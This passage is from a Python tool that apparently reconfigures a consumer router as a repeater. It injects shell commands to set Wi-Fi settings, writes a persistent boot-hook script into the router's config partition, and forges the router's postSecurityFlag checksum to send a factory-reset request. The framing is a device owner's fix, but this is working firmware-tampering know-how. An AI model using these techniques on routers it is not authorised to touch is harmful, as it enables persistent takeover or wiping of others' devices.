        self.inject(f"mib set WLAN1_MBSSIB_TBL.5.wpaPSK {psk}", "set uplink PSK")
        self.inject("mib set WLAN1_MBSSIB_TBL.5.encrypt 4", "set uplink encrypt WPA2")
        self.inject("mib set WLAN1_MBSSIB_TBL.5.wpa2UnicastCipher 2", "set uplink cipher AES")
        self.log("  Uplink configured")

    def persist_across_reboot(self):
        self.log("Installing boot hook so the fix survives reboot ...")
        script = (
            "(while true;do /bin/iwpriv wlan1-vxd set_mib a4_enable=0 "
            ">/dev/null 2>&1;/bin/usleep 500000;done) &"
        )
        self.inject(f"echo '{script}' > /var/config/run_customized_sdk.sh", "write hook")
        self.inject("chmod 755 /var/config/run_customized_sdk.sh; sync", "chmod hook")
        self.log("  Boot hook installed")

    def commit(self):
        self.log("Committing settings to router flash ...")
        self.inject("mib commit cs", "mib commit cs")
        self.log("  Settings committed")

    # ---------------------------------------------------------------- factory reset
    @staticmethod
    def _post_security_flag(input_str: str) -> str:
        """Compute the 16-bit folded complement checksum used by postTableEncrypt.

        Same algorithm as the router's common.js postTableEncrypt:
        fold 32-bit chunks into 16-bit, one's complement.
        """
        csum = 0
        i = 0
        n = len(input_str)
        while i < n:
            if i + 4 > n:
                if i < n:
                    csum += ord(input_str[i]) << 24
                if i + 1 < n:
                    csum += ord(input_str[i + 1]) << 16
                if i + 2 < n:
                    csum += ord(input_str[i + 2]) << 8
                break
            csum += (
                (ord(input_str[i]) << 24)
                + (ord(input_str[i + 1]) << 16)
                + (ord(input_str[i + 2]) << 8)
                + ord(input_str[i + 3])
            )
            i += 4
        csum = (csum & 0xFFFF) + (csum >> 16)
        csum &= 0xFFFF
        return str((~csum) & 0xFFFF)

    def factory_reset(self):
        """Reset the router to factory default settings.

        POST /boaform/formSaveConfig with name="reset" (the saveconf.asp
        factory reset form). Requires postSecurityFlag checksum.
        WARNING: This wipes all settings including admin credentials,
        Wi-Fi, DHCP, repeater patch. Router reboots to defaults.
        """
        self.log("Factory reset: resetting router to default settings ...")
        body = urllib.parse.urlencode({
            "reset": "Reset",
            "submit-url": "/saveconf.asp",
        })
        # postSecurityFlag is checksum of "<body>&"
        flag = self._post_security_flag(body + "&")
        post_body = body + "&postSecurityFlag=" + flag
        st, hd, data = self._raw_post(
            "/boaform/admin/formSaveConfig",
            post_body,
            referer="/saveconf.asp",
        )
        txt = data.decode("utf-8", "replace")
        self.log(f"  Factory reset HTTP {st}, len {len(txt)}")
        if "reset" in txt.lower() or st == 200:
            self.log("  Factory reset request sent - router will reboot to defaults.")
        else:
            self.log(f"  Factory reset response: {txt[:200]}")


def main():
    app = RepeaterTool()
    app.mainloop()


if __name__ == "__main__":
    main()
